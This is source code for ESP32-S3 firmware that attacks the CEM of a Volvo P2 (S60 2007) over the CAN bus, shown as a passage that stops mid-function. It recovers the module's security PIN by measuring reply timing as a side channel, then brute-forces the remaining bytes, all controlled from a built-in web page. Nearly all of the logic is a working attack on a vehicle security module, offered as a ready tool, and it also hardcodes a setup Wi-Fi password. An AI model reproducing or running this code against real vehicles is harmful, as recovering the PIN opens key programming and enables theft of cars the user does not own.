/*
 * Volvo Ultimate - ESP32-S3
 * HS-CAN tool for Volvo P2 CEM (S60 2007 / CEM-L, 500 kbit, extended id).
 *
 * GPIO17 = TWAI TX -> transceiver TXD
 * GPIO18 = TWAI RX -> transceiver RXD
 * Timing uses the longest recessive gap on RXD, same idea as the Teensy build.
 */

#include "types.h"
#include <WiFi.h>
#include <WebServer.h>
#include <Preferences.h>
#include <HTTPUpdate.h>
#include <WiFiClientSecure.h>
#include <driver/twai.h>
#include <soc/gpio_struct.h>
#include <esp_heap_caps.h>

#define CAN_TX_PIN GPIO_NUM_17
#define CAN_RX_PIN GPIO_NUM_18
#define CEM_HS_ID  0x50
#define CAN_CMD_ID 0xFFFFE
#define FW_VERSION "2.0"
static const char* FW_URL = "https://raw.githubusercontent.com/ic26avo-source/volvo-ultimate/main/firmware.bin";

static const char* SETUP_SSID = "Volvo-Setup";
static const char* SETUP_PASS = "setup1234";

static const uint8_t SHUFFLES[4][6] = {
  {0, 1, 2, 3, 4, 5},
  {3, 1, 5, 0, 2, 4},
  {5, 2, 1, 4, 0, 3},
  {2, 4, 5, 0, 3, 1}
};
static const uint32_t FULL_RANGES[7]  = {100, 50, 25, 12, 6, 3, 2};
static const uint32_t FULL_SAMPLES[7] = {10, 20, 50, 100, 200, 300, 400};

Preferences prefs;
WebServer server(80);

String homeSSID, homePASS;
bool wifiConfigured = false;

volatile bool searching = false;
volatile bool pauseSearch = false;
volatile bool found = false;
uint8_t pin[6] = {0};
uint8_t wirePin[6] = {0};
int knownBytes = 0;
uint32_t attempts = 0;
uint32_t startTime = 0;
uint32_t frozenSec = 0;
uint32_t txCount = 0;
uint32_t rxCount = 0;
int lastGap = 0;
int lastRtt = 0;
uint32_t replyMin = 50;
uint32_t replyAvg = 100;
uint32_t replyMax = 150;

int algoMode = 1;
int shuffleIdx = 1;
int calcBytes = 3;
int simpleSamples = 8;
int sampleScale = 20;
int logSize = 10000;
int metric = 0;
bool revealAll = false;
volatile bool pinSavePending = false;
String savedPin;

char statusBuf[96] = "Idle";
portMUX_TYPE statusMux = portMUX_INITIALIZER_UNLOCKED;
static volatile bool updating = false;
static volatile uint32_t updGen = 0;
static int updStage = 0;
static int updPct = 0;
static uint32_t updStartMs = 0;
static uint32_t updFrozenSec = 0;
static char updDetail[80] = "Ожидание";

struct LogEntry {
  uint8_t pin[6];
  uint16_t gap_us;
  uint16_t rtt_us;
  uint8_t ok;
};
LogEntry* logBuf = nullptr;
int logIdx = 0;
int logCount = 0;

static uint8_t binToBcd(uint8_t v) { return ((v / 10) << 4) | (v % 10); }
static uint8_t bcdToBin(uint8_t v) { return ((v >> 4) * 10) + (v & 0x0f); }

static void setStatus(const char* s) {
  portENTER_CRITICAL(&statusMux);
  strncpy(statusBuf, s, sizeof(statusBuf) - 1);
  statusBuf[sizeof(statusBuf) - 1] = 0;
  portEXIT_CRITICAL(&statusMux);
}

static void copyStatus(char* out, size_t n) {
  portENTER_CRITICAL(&statusMux);
  strncpy(out, statusBuf, n - 1);
  out[n - 1] = 0;
  portEXIT_CRITICAL(&statusMux);
}

static void toWire(const uint8_t* logical, uint8_t* wire) {
  memset(wire, 0, 6);
  const uint8_t* sh = SHUFFLES[shuffleIdx & 3];
  for (int i = 0; i < 6; i++) wire[sh[i]] = logical[i];
}

static String pinText() {
  bool known[6] = {};
  const uint8_t* sh = SHUFFLES[shuffleIdx & 3];
  int n = (found || revealAll) ? 6 : knownBytes;
  for (int i = 0; i < n && i < 6; i++) known[sh[i]] = true;
  String s;
  for (int i = 0; i < 6; i++) {
    if (i) s += ' ';
    if (known[i]) {
      char b[3];
      snprintf(b, sizeof(b), "%02X", wirePin[i]);
      s += b;
    } else {
      s += "--";
    }
  }
  return s;
}

static void addLog(const uint8_t* wire, uint32_t gap, uint32_t rtt, bool ok) {
  if (!logBuf || logSize <= 0) return;
  LogEntry& e = logBuf[logIdx];
  memcpy(e.pin, wire, 6);
  e.gap_us = gap > 65535 ? 65535 : gap;
  e.rtt_us = rtt > 65535 ? 65535 : rtt;
  e.ok = ok ? 1 : 0;
  logIdx = (logIdx + 1) % logSize;
  if (logCount < logSize) logCount++;
}

static bool allocLog(int size) {
  if (size < 100) size = 100;
  if (size > 10000) size = 10000;
  LogEntry* p = (LogEntry*)ps_malloc(size * sizeof(LogEntry));
  if (!p) p = (LogEntry*)malloc(size * sizeof(LogEntry));
  if (!p) return false;
  if (logBuf) free(logBuf);
  logBuf = p;
  logSize = size;
  logIdx = 0;
  logCount = 0;
  return true;
}

static inline uint32_t cpuCycles() {
  uint32_t c;
  __asm__ __volatile__("rsr %0, ccount" : "=a"(c));
  return c;
}

static uint32_t measureGapUs() {
  const uint32_t hz = getCpuFrequencyMhz() * 1000000UL;
  const uint32_t window = (hz / 1000UL) * 2UL;
  const uint32_t mask = 1UL << CAN_RX_PIN;
  uint32_t start = cpuCycles();
  uint32_t limit = start + window;
  uint32_t maxHigh = 0;
  uint32_t edges = 0;
  uint32_t runStart = start;
  int last = -1;

  // Interrupts off only on this core. CAN driver runs on core 0, so its ISR keeps reading the bus.
  portDISABLE_INTERRUPTS();
  while ((int32_t)(limit - cpuCycles()) > 0) {
    int level = (GPIO.in & mask) ? 1 : 0;
    if (last < 0) {
      last = level;
      runStart = cpuCycles();
      continue;
    }
    if (level == last) continue;
    uint32_t now = cpuCycles();
    edges++;
    if (last == 1) {
      uint32_t run = now - runStart;
      if (run > maxHigh) maxHigh = run;
    }
    runStart = now;
    last = level;
  }
  uint32_t tail = cpuCycles() - runStart;
  if (last == 1 && tail > maxHigh) maxHigh = tail;
  portENABLE_INTERRUPTS();

  if (edges < 2) return 0;
  return (uint32_t)((uint64_t)maxHigh * 1000000ULL / hz);
}

static volatile bool canPauseGuard = false;
static volatile bool canNeedInstall = true;
static volatile bool canReady = false;
static volatile uint32_t canOverrun = 0;

static bool initCAN() {
  twai_general_config_t g = TWAI_GENERAL_CONFIG_DEFAULT(CAN_TX_PIN, CAN_RX_PIN, TWAI_MODE_NORMAL);
  g.rx_queue_len = 64;
  g.tx_queue_len = 8;
  twai_timing_config_t t = TWAI_TIMING_CONFIG_500KBITS();
  twai_filter_config_t f = TWAI_FILTER_CONFIG_ACCEPT_ALL();
  if (twai_driver_install(&g, &t, &f) != ESP_OK) return false;
  twai_reconfigure_alerts(TWAI_ALERT_BUS_OFF | TWAI_ALERT_BUS_RECOVERED | TWAI_ALERT_RX_FIFO_OVERRUN, NULL);
  return twai_start() == ESP_OK;
}

static void canGuardTask(void*) {
  while (true) {
    if (canPauseGuard) {
      vTaskDelay(pdMS_TO_TICKS(10));
      continue;
    }
    if (canNeedInstall) {
      twai_stop();
      twai_driver_uninstall();
      canReady = initCAN();
      canNeedInstall = false;
      vTaskDelay(pdMS_TO_TICKS(10));
      continue;
    }
    uint32_t alerts = 0;
    twai_read_alerts(&alerts, pdMS_TO_TICKS(50));
    if (alerts & TWAI_ALERT_RX_FIFO_OVERRUN) canOverrun++;
    if (alerts & TWAI_ALERT_BUS_OFF) twai_initiate_recovery();
    if (alerts & TWAI_ALERT_BUS_RECOVERED) twai_start();
  }
}

static void drainRx() {
  twai_message_t dump;
  while (twai_receive(&dump, 0) == ESP_OK) {}
}

static bool sendRaw(const uint8_t data[8], Attempt* out, bool timed) {
  twai_message_t m = {};
  m.identifier = CAN_CMD_ID;
  m.extd = 1;
  m.data_length_code = 8;
  memcpy(m.data, data, 8);

  drainRx();
  uint32_t t0 = micros();
  if (twai_transmit(&m, pdMS_TO_TICKS(20)) != ESP_OK) return false;
  txCount++;

  uint32_t gap = timed ? measureGapUs() : 0;
  Attempt local = {};
  local.gap = gap;
  uint32_t until = millis() + 5;
  while ((int32_t)(until - millis()) > 0) {
    twai_message_t r;
    if (twai_receive(&r, 0) != ESP_OK) continue;
    rxCount++;
    if ((r.identifier & 0xFFFF) != 0x0003) continue;
    local.got = true;
    local.id = r.identifier;
    local.rtt = micros() - t0;
    memcpy(local.reply, r.data, 8);
    local.unlocked = (r.data[0] == CEM_HS_ID && r.data[1] == 0xB9 && r.data[2] == 0x00);
    break;
  }
  lastGap = gap;
  lastRtt = local.got ? (int)local.rtt : -1;
  if (out) *out = local;
  return true;
}

static void rememberPin() { pinSavePending = true; }

static uint32_t sampleOf(const Attempt& a) {
  if (metric == 1) return a.got ? a.rtt : 0;
  return a.gap;
}

static bool sendUnlock(const uint8_t* logical, Attempt* out, bool timed, bool store) {
  uint8_t data[8] = {CEM_HS_ID, 0xBE, 0, 0, 0, 0, 0, 0};
  const uint8_t* sh = SHUFFLES[shuffleIdx & 3];
  for (int i = 0; i < 6; i++) data[2 + sh[i]] = logical[i];
  uint8_t wire[6];
  memcpy(wire, data + 2, 6);
  bool sent = sendRaw(data, out, timed);
  if (!sent) return false;
  attempts++;
  bool ok = out && out->unlocked;
  if (store || ok) addLog(wire, out ? out->gap : 0, (out && out->got) ? out->rtt : 0, ok);
  if (ok) {
    memcpy(wirePin, wire, 6);
    memcpy(pin, logical, 6);
    knownBytes = 6;
    revealAll = true;
    found = true;
    searching = false;
    setStatus("PIN verified");
    rememberPin();
  }
  if ((attempts & 7) == 0) vTaskDelay(1);
  return sent;
}

static void profileBaseline() {
  setStatus("Profiling");
  double g = 0, r = 0, g2 = 0, r2 = 0;
  uint32_t n = 0;
  uint8_t trial[6];
  for (int i = 0; i < 200 && searching; i++) {
    while (pauseSearch && searching) vTaskDelay(1);
    for (int j = 0; j < 6; j++) trial[j] = binToBcd(random(0, 100));
    Attempt a;
    if (!sendUnlock(trial, &a, true, true)) continue;
    g += a.gap;
    g2 += (double)a.gap * a.gap;
    if (a.got) {
      r += a.rtt;
      r2 += (double)a.rtt * a.rtt;
    }
    n++;
  }
  if (n == 0) n = 1;
  double vg = g2 / n - (g / n) * (g / n);
  double vr = r2 / n - (r / n) * (r / n);
  metric = (vg < 9.0 && vr > vg) ? 1 : 0;
  replyAvg = (uint32_t)((metric ? (r / n) : (g / n)));
  if (replyAvg < 2) replyAvg = 2;
  replyMin = replyAvg / 2;
  if (replyMin < 1) replyMin = 1;
  replyMax = replyAvg + replyAvg / 2;
  if (replyMax < replyMin + 8) replyMax = replyMin + 8;
  if (replyMax > replyMin + 1500) replyMax = replyMin + 1500;
  char buf[96];
  snprintf(buf, sizeof(buf), "Profile %s %lu us", metric ? "rtt" : "gap", (unsigned long)replyAvg);
  setStatus(buf);
}

static void sortCand(Cand* a, uint32_t n) {
  for (uint32_t i = 1; i < n; i++) {
    Cand key = a[i];
    int j = (int)i - 1;
    while (j >= 0 && a[j].score < key.score) {
      a[j + 1] = a[j];
      j--;
    }
    a[j + 1] = key;
  }
}

static bool searchRange(uint8_t* seq, uint32_t pos, uint32_t range, uint32_t samples) {
  if (replyMax <= replyMin + 1) return false;
  uint32_t span = replyMax - replyMin;
  uint32_t* hist = (uint32_t*)malloc(span * sizeof(uint32_t));
  if (!hist) {
    setStatus("No RAM for histogram");
    searching = false;
    return true;
  }
  Cand seqOut[100];

  for (uint32_t n = 0; n < range && searching; n++) {
    while (pauseSearch && searching) vTaskDelay(1);
    pin[pos] = seq[n];
    memset(hist, 0, span * sizeof(uint32_t));
    for (uint32_t pin2 = 0; pin2 < 100 && searching; pin2++) {
      if (pos + 1 < 6) pin[pos + 1] = binToBcd(pin2);
      for (uint32_t j = 0; j < samples && searching; j++) {
        while (pauseSearch && searching) vTaskDelay(1);
        if (pos + 2 < 6) {
          pin[pos + 2] = (range < 100) ? (uint8_t)random(100, 256) : binToBcd(j % 100);
        }
        Attempt a;
        if (!sendUnlock(pin, &a, true, true)) continue;
        if (found) {
          free(hist);
          return true;
        }
        uint32_t idx = sampleOf(a);
        if (idx < replyMin) idx = replyMin;
        if (idx >= replyMax) idx = replyMax - 1;
        hist[idx - replyMin]++;
      }
    }
    if (pos + 1 < 6) pin[pos + 1] = 0;
    if (pos + 2 < 6) pin[pos + 2] = 0;

    uint32_t prod = 0;
    for (uint32_t k = replyMin; k < replyMax; k++) prod += hist[k - replyMin] * k;
    seqOut[n].value = pin[pos];
    seqOut[n].score = prod;

    toWire(pin, wirePin);
    knownBytes = pos + 1;
    char buf[96];
    snprintf(buf, sizeof(buf), "Full byte %lu  %lu/%lu", (unsigned long)pos, (unsigned long)(n + 1), (unsigned long)range);
    setStatus(buf);
  }
  free(hist);
  if (!searching) return true;

  sortCand(seqOut, range);
  for (uint32_t i = 0; i < range; i++) seq[i] = seqOut[i].value;
  if (range == 2) {
    pin[pos] = seqOut[0].value;
    toWire(pin, wirePin);
    knownBytes = pos + 1;
  }
  return !searching;
}

static void runFull() {
  memset(pin, 0, sizeof(pin));
  knownBytes = 0;
  found = false;
  profileBaseline();
  if (!searching) return;

  int bytes = calcBytes;
  if (bytes < 1) bytes = 1;
  if (bytes > 4) bytes = 4;

  for (int pos = 0; pos < bytes && searching; pos++) {
    uint8_t seq[100];
    for (int i = 0; i < 100; i++) seq[i] = binToBcd(i);
    for (int step = 0; step < 7 && searching; step++) {
      uint32_t samples = FULL_SAMPLES[step] * (uint32_t)sampleScale / 100;
      if (samples < 1) samples = 1;
      if (searchRange(seq, pos, FULL_RANGES[step], samples)) return;
    }
  }
  if (!found && searching) {
    toWire(pin, wirePin);
    knownBytes = bytes;
    setStatus("Prefix ready");
  }
}

static void runSimple() {
  memset(pin, 0, sizeof(pin));
  knownBytes = 0;
  found = false;
  int bytes = calcBytes;
  if (bytes < 1) bytes = 1;
  if (bytes > 4) bytes = 4;
  int samples = simpleSamples < 1 ? 1 : simpleSamples;

  for (int pos = 0; pos < bytes && searching; pos++) {
    uint8_t best = 0;
    uint32_t bestAvg = 0;
    for (int v = 0; v < 100 && searching; v++) {
      while (pauseSearch && searching) vTaskDelay(1);
      pin[pos] = binToBcd(v);
      uint64_t sum = 0;
      uint32_t n = 0;
      for (int s = 0; s < samples && searching; s++) {
        while (pauseSearch && searching) vTaskDelay(1);
        if (pos + 1 < 6) pin[pos + 1] = binToBcd(random(0, 100));
        Attempt a;
        if (!sendUnlock(pin, &a, true, true)) continue;
        if (found) return;
        sum += sampleOf(a);
        n++;
        vTaskDelay(1);
      }
      if (pos + 1 < 6) pin[pos + 1] = 0;
      uint32_t avg = n ? (uint32_t)(sum / n) : 0;
      if (avg > bestAvg) {
        bestAvg = avg;
        best = pin[pos];
      }
      toWire(pin, wirePin);
      knownBytes = pos + 1;
      char buf[96];
      snprintf(buf, sizeof(buf), "Simple byte %d  %d/99", pos, v);
      setStatus(buf);
    }
    pin[pos] = best;
    toWire(pin, wirePin);
    knownBytes = pos + 1;
  }
  if (!found && searching) {
    toWire(pin, wirePin);
    knownBytes = bytes;
    setStatus("Prefix ready");
  }
}

static void bruteRest(int from) {
  if (from < 2) {
    setStatus("Set Bytes to 2, 3 or 4");
    searching = false;
    return;
  }
  if (from > 6) from = 6;
  int left = 6 - from;
  for (int j = from; j < 6; j++) pin[j] = 0;
  if (left == 0) {
    Attempt a;
    sendUnlock(pin, &a, false, true);
    if (!found) {
      setStatus("Not verified");
      searching = false;
    }
    return;
  }
  uint32_t total = 1;
  for (int i = 0; i < left; i++) total *= 100;
  uint32_t t0 = millis();
  revealAll = true;
  for (uint32_t n = 0; n < total && searching && !found; n++) {
    while (pauseSearch && searching) vTaskDelay(1);
    uint32_t v = n;
    for (int j = from; j < 6; j++) {
      pin[j] = binToBcd(v % 100);
      v /= 100;
    }
    Attempt a;
    sendUnlock(pin, &a, false, (n % 200) == 0);
    if (found) return;
    if ((n & 127) == 0) {
      toWire(pin, wirePin);
      knownBytes = 6;
      uint32_t el = millis() - t0;
      uint32_t done = n + 1;
      uint32_t eta = (uint32_t)(((uint64_t)el / done) * (total - done) / 1000);
      char buf[96];
      snprintf(buf, sizeof(buf), "Check %lu%%  ETA %lus",
               (unsigned long)(((uint64_t)done * 100) / total), (unsigned long)eta);
      setStatus(buf);
    }
  }
  if (!found && searching) {
    setStatus("Not verified");
    searching = false;
  }
}

static void searchTask(void*) {
  while (true) {
    if (searching && !found) {
      if (algoMode == 0) runSimple();
      else runFull();
      if (searching && !found) bruteRest(knownBytes);
    } else {
      vTaskDelay(pdMS_TO_TICKS(50));
    }
  }
}

static const char SETUP_HTML[] PROGMEM = R"rawliteral(
<!DOCTYPE html>
<html>
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<title>Volvo Ultimate</title>
<style>
body{margin:0;min-height:100vh;font-family:system-ui,Segoe UI,sans-serif;color:#d7e6f7;
background:radial-gradient(1200px 500px at 50% -10%,#16345c 0%,#070d18 55%)}
.box{max-width:440px;margin:28px auto;padding:22px;border:1px solid #1d3e66;border-radius:16px;
background:rgba(10,20,36,.92);box-shadow:0 20px 50px rgba(0,0,0,.35)}
h2{margin:0 0 6px;font-weight:600;letter-spacing:.08em;color:#9fd0ff}
p.sub{margin:0 0 16px;color:#7f93ad;font-size:13px}
input{width:100%;padding:12px 14px;margin:8px 0;border:1px solid #24486f;border-radius:10px;
background:#0b1524;color:#e8f2ff;box-sizing:border-box}
input[type=checkbox]{width:auto;margin-right:8px}
label{display:block;margin:8px 0;color:#b7c9de}
button{width:100%;padding:12px;margin-top:8px;border:1px solid #3d7eb8;border-radius:10px;
background:#12304f;color:#d7ecff;font-size:15px;cursor:pointer}
.nets{background:#0b1524;border:1px solid #1d3e66;padding:8px;border-radius:10px;max-height:160px;overflow:auto;margin:8px 0}
.net{padding:8px;cursor:pointer;border-bottom:1px solid #17324f;color:#c5d8ee}
a{color:#8ebfff}
</style>
</head>
<body>
<div class="box">
<h2>WIFI LINK</h2>
<p class="sub">Connect the board to the home network</p>
<button type="button" onclick="scan()">Scan networks</button>
<div class="nets" id="nets">Press Scan</div>
<form action="/savewifi" method="POST">
<input name="ssid" id="ssid" placeholder="SSID" required>
<input name="pass" type="password" placeholder="Password">
<label><input type="checkbox" name="remember" checked> Remember this network</label>
<button type="submit">Connect</button>
</form>
<p><a href="/?main=1">Open interface without home WiFi</a></p>
</div>
<script>
function scan(){
  document.getElementById('nets').textContent='Scanning...';
  fetch('/scan').then(r=>r.json()).then(nets=>{
    const box=document.getElementById('nets');
    box.innerHTML='';
    if(!nets.length){box.textContent='No networks';return;}
    nets.forEach(n=>{
      const d=document.createElement('div');
      d.className='net';
      d.textContent=n.ssid+' ('+n.rssi+' dBm)';
      d.onclick=()=>{document.getElementById('ssid').value=n.ssid;};
      box.appendChild(d);
    });
  }).catch(()=>{document.getElementById('nets').textContent='Scan failed';});
}
</script>
</body>
</html>
)rawliteral";

static const char MAIN_HTML[] PROGMEM = R"rawliteral(
<!DOCTYPE html>
<html>
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<title>Volvo Ultimate</title>
<style>
body{margin:0;min-height:100vh;font-family:system-ui,Segoe UI,sans-serif;color:#d7e6f7;
background:radial-gradient(1200px 520px at 50% -12%,#14345e 0%,#070d18 58%)}
.container{max-width:980px;margin:22px auto;padding:18px;border:1px solid #1d3e66;border-radius:18px;
background:rgba(9,18,32,.94);box-shadow:0 24px 60px rgba(0,0,0,.4)}
header{display:flex;align-items:center;gap:14px;margin-bottom:16px}
.mark{width:42px;height:42px;border-radius:12px;display:grid;place-items:center;font-weight:700;
background:linear-gradient(160deg,#1a4e86,#0c223c);border:1px solid #3d7eb8;color:#d7ecff}
h1{margin:0;font-size:20px;letter-spacing:.14em;font-weight:650;color:#e7f3ff}
h2{margin:0 0 8px;font-size:16px;letter-spacing:.08em;color:#d7ecff;font-weight:600}
.sub{margin:2px 0 0;color:#7f93ad;font-size:12px;letter-spacing:.08em}
.fw{margin-left:auto;color:#8eb6dc;font-size:12px;border:1px solid #24507a;border-radius:999px;padding:4px 10px}
.layout{display:flex;gap:14px;align-items:flex-start}
nav{width:190px;flex:0 0 190px;background:#0c1728;border:1px solid #1c3d63;border-radius:14px;padding:8px}
nav button{display:block;width:100%;text-align:left;margin:0 0 6px;background:transparent;border-color:#1c3d63}
nav button.on{background:#12304f;border-color:#3d7eb8;color:#e7f3ff}
.main{flex:1;min-width:0}
.view{display:none}
.view.on{display:block}
.panel{background:#0c1728;border:1px solid #1c3d63;border-radius:14px;padding:14px}
.panel+.panel{margin-top:12px}
.row{display:flex;justify-content:space-between;align-items:center}
.k{color:#7f93ad;font-size:12px;letter-spacing:.12em}
.pill{border-radius:999px;padding:4px 10px;background:#12263d;color:#c5dff8;font-weight:600}
.pin{font-family:ui-monospace,Consolas,monospace;font-size:28px;text-align:center;letter-spacing:3px;
margin:14px 0;color:#9fd4ff}
.meters{display:grid;grid-template-columns:repeat(3,1fr);gap:8px}
.meters div{background:#091321;border:1px solid #173456;border-radius:10px;padding:8px 10px}
.meters span{display:block;color:#7f93ad;font-size:11px;letter-spacing:.06em}
.meters b{font-family:ui-monospace,Consolas,monospace;font-weight:600;color:#e7f2ff}
.info{color:#8ea4bd;font-size:13px;margin-top:8px}
.actions{display:flex;flex-wrap:wrap;gap:8px;margin-top:12px}
button{background:#102844;color:#d7ecff;border:1px solid #2f6fa8;padding:10px 14px;border-radius:10px;cursor:pointer}
button.stop{background:#3a1520;border-color:#a33b4a;color:#ffb4be}
label{display:flex;align-items:center;justify-content:space-between;gap:12px;margin:8px 0;color:#b7c9de;font-size:14px}
input,select{padding:7px 8px;border-radius:8px;border:1px solid #24486f;background:#091321;color:#e8f2ff}
pre{white-space:pre-wrap;background:#070f1c;border:1px solid #1c3d63;padding:12px;border-radius:12px;
min-height:48px;margin-top:12px;color:#c5d7ea;font-family:ui-monospace,Consolas,monospace}
a{color:#8ebfff}
.ok{color:#3dd68c !important}
.bad{color:#ff6b7a !important}
.run{color:#7ec8ff !important}
.bar{height:10px;margin:10px 0;background:#091321;border:1px solid #173456;border-radius:99px;overflow:hidden}
.bar i{display:block;height:100%;width:0;background:#3d8bfd}
.bar.ok i{background:#3dd68c}
.bar.bad i{background:#ff6b7a}
@media(max-width:720px){
.layout{flex-direction:column}
nav{width:auto;flex:none;display:flex;gap:6px;overflow:auto}
nav button{width:auto;white-space:nowrap;margin:0}
}
</style>
</head>
<body>
<div class="container">
<header>
<div class="mark">VU</div>
<div><h1>VOLVO ULTIMATE</h1><p class="sub">S60 · CEM · HS-CAN 500</p></div>
<div class="fw">FW 2.0</div>
</header>
<div class="layout">
<nav>
<button class="on" onclick="openView('v-work',this)">Работа</button>
<button onclick="openView('v-diag',this)">Диагностика</button>
<button onclick="openView('v-log',this)">Журнал</button>
<button onclick="openView('v-set',this)">Настройки</button>
</nav>
<div class="main">
<section id="v-work" class="view on">
<div class="panel">
<div class="row"><span class="k">STATUS</span><b id="status" class="pill">Idle</b></div>
<div class="pin" id="pin">-- -- -- -- -- --</div>
<div class="meters">
<div><span>ATTEMPTS</span><b id="attempts">0</b></div>
<div><span>TIME</span><b id="time">0</b></div>
<div><span>GAP µs</span><b id="gap">-</b></div>
<div><span>RTT µs</span><b id="rtt">-</b></div>
<div><span>TX</span><b id="tx">0</b></div>
<div><span>RX</span><b id="rx">0</b></div>
<div><span>OVF</span><b id="ovf">0</b></div>
<div><span>AVG GAP</span><b id="avg">-</b></div>
</div>
<div class="info" id="net"></div>
<div class="info" id="saved"></div>
<div class="actions">
<button onclick="go('/start')">Start</button>
<button class="stop" onclick="go('/stop')">Stop</button>
</div>
</div>
</section>
<section id="v-diag" class="view">
<div class="panel">
<h2>Диагностика</h2>
<p class="info">Зажигание во втором положении. Мотор можно не запускать.</p>
<div class="actions">
<button onclick="show('/check')">Проверка CEM</button>
<button onclick="show('/codes')">Ошибки CEM</button>
<button onclick="show('/info')">Номер детали</button>
<button onclick="show('/listen')">Кто на шине</button>
<button onclick="show('/speedscan')">Скорость шины</button>
<button onclick="show('/testframe')">Пробный запрос</button>
</div>
</div>
</section>
<section id="v-log" class="view">
<div class="panel">
<h2>Журнал</h2>
<p class="info">Файл попыток для разбора на компьютере.</p>
<button onclick="window.open('/export','_blank')">Export log</button>
</div>
</section>
<section id="v-set" class="view">
<div class="panel">
<h2>Настройки</h2>
<label>Алгоритм
<select id="algo" onchange="saveAlgo(this.value)">
<option value="0">Simple</option>
<option value="1">Full</option>
</select>
</label>
<label>Байты <input id="bytes" type="number" min="2" max="4" value="3" style="width:72px"></label>
<label>Выборки <input id="samples" type="number" min="1" max="50" value="8" style="width:72px"></label>
<label>Масштаб % <input id="scale" type="number" min="1" max="100" value="20" style="width:72px"></label>
<label>Перестановка <input id="shuffle" type="number" min="0" max="3" value="1" style="width:72px"></label>
<label>Журнал <input id="logsize" type="number" min="100" max="10000" value="2000" style="width:90px"></label>
<button onclick="saveSettings()">Сохранить</button>
<p class="info">Full ищет первые байты по времени ответа, затем проверяет остальные сочетания. Для S60 2007 перестановка 1. Три байта — около миллиона проверок.</p>
</div>
<div class="panel">
<h2>Wi-Fi</h2>
<p class="info" id="wifi-note"></p>
<p><a href="/?setup=1">Открыть настройку сети</a></p>
</div>
<div class="panel">
<h2>Прошивка</h2>
<p class="info">Нужна домашняя сеть, не точка Volvo-Setup. Питание не выключать.</p>
<div class="row"><span class="k">ЭТАП</span><b id="upd-text">Ожидание</b></div>
<div class="bar"><i id="upd-bar"></i></div>
<div class="row"><span id="upd-pct">0%</span><span id="upd-sec">0 с</span></div>
<button onclick="show('/updatefw')">Обновить прошивку</button>
</div>
</section>
<pre id="out"></pre>
</div>
</div>
</div>
<script>
function openView(id,btn){
  document.querySelectorAll('.view').forEach(function(v){v.classList.remove('on');});
  document.querySelectorAll('nav button').forEach(function(b){b.classList.remove('on');});
  document.getElementById(id).classList.add('on');
  if(btn) btn.classList.add('on');
}
function go(u){fetch(u);}
function show(u){
  document.getElementById('out').textContent='...';
  fetch(u).then(r=>r.text()).then(t=>{document.getElementById('out').textContent=t;});
}
function saveAlgo(v){fetch('/setalgo?mode='+v);}
function saveSettings(){
  const q=new URLSearchParams({
    algo:document.getElementById('algo').value,
    bytes:document.getElementById('bytes').value,
    samples:document.getElementById('samples').value,
    scale:document.getElementById('scale').value,
    shuffle:document.getElementById('shuffle').value,
    logsize:document.getElementById('logsize').value
  });
  fetch('/savesettings?'+q).then(r=>r.text()).then(t=>{document.getElementById('out').textContent=t;});
}
function tone(s){
  s=(s||'').toLowerCase();
  if(s.indexOf('not verified')>=0||s.indexOf('error')>=0||s.indexOf('fail')>=0) return 'bad';
  if(s.indexOf('verified')>=0) return 'ok';
  if(s.indexOf('search')>=0||s.indexOf('check')>=0||s.indexOf('profile')>=0||s.indexOf('update')>=0||s.indexOf('download')>=0) return 'run';
  return '';
}
function paint(id,cls){var e=document.getElementById(id);e.className=cls;}
function update(){
  fetch('/status').then(r=>r.json()).then(d=>{
    document.getElementById('status').textContent=d.status;
    document.getElementById('pin').textContent=d.pin;
    document.getElementById('attempts').textContent=d.attempts;
    document.getElementById('time').textContent=d.time;
    document.getElementById('gap').textContent=d.gap;
    document.getElementById('rtt').textContent=d.rtt;
    document.getElementById('tx').textContent=d.tx;
    document.getElementById('rx').textContent=d.rx;
    document.getElementById('ovf').textContent=d.ovf;
    document.getElementById('avg').textContent=d.avg;
    document.getElementById('net').textContent=d.net;
    document.getElementById('saved').textContent=d.saved ? ('Saved '+d.saved) : '';
    var note=document.getElementById('wifi-note');
    if(note) note.textContent=d.net;
    var ut=document.getElementById('upd-text');
    if(ut){
      ut.textContent=d.updText||'Ожидание';
      ut.className=d.updStage==4?'ok':(d.updStage==5?'bad':(d.updStage>0?'run':''));
      document.getElementById('upd-pct').textContent=(d.updPct||0)+'%';
      document.getElementById('upd-sec').textContent=(d.updSec||0)+' с';
      var bar=document.getElementById('upd-bar');
      bar.style.width=(d.updPct||0)+'%';
      bar.parentNode.className='bar'+(d.updStage==4?' ok':(d.updStage==5?' bad':''));
    }
    var t=tone(d.status);
    paint('status','pill '+t);
    paint('pin','pin '+t);
    paint('rx',d.rx>0?'ok':(d.tx>0?'bad':''));
    paint('ovf',d.ovf>0?'bad':'ok');
    if(document.activeElement.tagName!=='INPUT' && document.activeElement.tagName!=='SELECT'){
      document.getElementById('algo').value=d.algo;
      document.getElementById('bytes').value=d.bytes;
      document.getElementById('samples').value=d.samples;
      document.getElementById('scale').value=d.scale;
      document.getElementById('shuffle').value=d.shuffle;
      document.getElementById('logsize').value=d.logSize;
    }
  }).catch(()=>{});
}
setInterval(update,700);
update();
</script>
</body>
</html>
)rawliteral";

static String jsonEscape(const String& in) {
  String o;
  o.reserve(in.length() + 4);
  for (unsigned i = 0; i < in.length(); i++) {
    char c = in[i];
    if (c == '"' || c == '\\') o += '\\';
    if ((uint8_t)c >= 32) o += c;
  }
  return o;
}

static void handleRoot() {
  if (server.hasArg("setup")) {
    server.send_P(200, "text/html", SETUP_HTML);
    return;
  }
  if (server.hasArg("main") || wifiConfigured || WiFi.status() == WL_CONNECTED) {
    server.send_P(200, "text/html", MAIN_HTML);
    return;
  }
  server.send_P(200, "text/html", SETUP_HTML);
}

static void handleScan() {
  int n = WiFi.scanNetworks();
  String json = "[";
  int shown = 0;
  for (int i = 0; i < n && shown < 15; i++) {
    String ssid = WiFi.SSID(i);
    if (!ssid.length()) continue;
    if (shown) json += ',';
    json += "{\"ssid\":\"" + jsonEscape(ssid) + "\",\"rssi\":" + String(WiFi.RSSI(i)) + "}";
    shown++;
  }
  json += "]";
  WiFi.scanDelete();
  server.send(200, "application/json", json);
}

static void handleSaveWiFi() {
  if (!server.hasArg("ssid")) {
    server.send(400, "text/plain", "SSID required");
    return;
  }
  homeSSID = server.arg("ssid");
  homePASS = server.arg("pass");
  bool remember = server.hasArg("remember");
  prefs.begin("wifi", false);
  if (remember) {
    prefs.putString("ssid", homeSSID);
    prefs.putString("pass", homePASS);
    prefs.putBool("ok", true);
    wifiConfigured = true;
  } else {
    prefs.putBool("ok", false);
